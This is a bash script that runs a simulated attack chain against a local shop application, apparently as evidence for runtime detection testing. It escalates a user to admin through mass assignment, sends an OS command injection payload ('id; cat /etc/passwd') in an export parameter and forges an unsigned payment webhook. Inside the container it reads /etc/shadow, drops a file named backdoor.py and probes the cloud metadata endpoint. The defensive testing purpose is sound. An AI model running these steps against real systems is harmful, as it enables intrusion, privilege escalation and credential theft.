#!/usr/bin/env bash
# Runtime attack simulation on the test stand (evidence for Falco, GOST 5.24).
# Scenario: an ordinary user escalates to admin through mass assignment (A4)
# and runs OS commands through the export endpoint (A2). Then an operator-like
# "docker exec" session reads credentials and installs tools.
# Every step is allowed to fail: on the fixed version the chain is blocked.
set -uo pipefail

API="${API:-http://localhost:8000}"
APP_CONTAINER="${APP_CONTAINER:-secure-shop-app-1}"
OUT="${OUT:-reports}"
LOG="$OUT/attack-simulation.log"
mkdir -p "$OUT"
: > "$LOG"
say() { echo "$*" | tee -a "$LOG"; }

say "== 1. register attacker account"
curl -s -X POST "$API/api/auth/register" -H 'Content-Type: application/json' \
  -d '{"email":"attacker@example.com","password":"Attacker-Pass-1"}' >> "$LOG"; echo >> "$LOG"
TOKEN=$(curl -s -X POST "$API/api/auth/login" -H 'Content-Type: application/json' \
  -d '{"email":"attacker@example.com","password":"Attacker-Pass-1"}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin).get("access_token",""))')
H="Authorization: Bearer $TOKEN"

say "== 2. privilege escalation via mass assignment (A4)"
ROLE=$(curl -s -X PATCH "$API/api/users/me" -H "$H" -H 'Content-Type: application/json' \
  -d '{"role":"admin"}' | python3 -c 'import sys,json;print(json.load(sys.stdin).get("role","?"))')
say "role after PATCH: $ROLE"

say "== 3. OS command injection via export (A2)"
CODE=$(curl -s -o /tmp/inj.json -w '%{http_code}' -X POST -H "$H" \
  "$API/api/admin/export?table=orders%3Bid%3Bcat%20/etc/passwd%20%7C%20head%20-3")
say "export with injected command -> HTTP $CODE"; cat /tmp/inj.json >> "$LOG"; echo >> "$LOG"

say "== 4. forged payment webhook (A8)"
CODE=$(curl -s -o /dev/null -w '%{http_code}' -X POST "$API/api/payments/webhook" \
  -H 'Content-Type: application/json' \
  -d '{"payment_id":"none","order_id":1,"status":"succeeded","amount":"0"}')
say "webhook without signature -> HTTP $CODE"

say "== 5. interactive session in the container (Falco: shell, sensitive file, drift)"
docker exec "$APP_CONTAINER" sh -c 'id; cat /etc/shadow | head -2' >> "$LOG" 2>&1
docker exec "$APP_CONTAINER" pip --version >> "$LOG" 2>&1
docker exec "$APP_CONTAINER" sh -c 'echo x > /app/backdoor.py' >> "$LOG" 2>&1
docker exec "$APP_CONTAINER" curl -s -m 2 http://169.254.169.254/ >> "$LOG" 2>&1

say "== done"
exit 0
